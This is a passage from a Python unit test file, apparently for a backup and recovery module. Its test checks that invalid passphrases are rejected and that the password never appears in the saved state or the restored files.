        self.assertFalse(self.backup.exists())

    def test_passwords_are_validated_and_not_written_to_state(self):
        for password in ("short", "valid length but\nnewline", None, "x" * 1025):
            with self.subTest(password=type(password).__name__):
                self.assert_error("invalid_passphrase", recovery.create_backup, self.state, self.backup, password)
        self.make_backup(); self.restore()
        for directory in (self.state, self.target):
            for data in self.contents(directory).values():
                self.assertNotIn(PASSWORD.encode(), data)


if __name__ == "__main__":
    unittest.main()
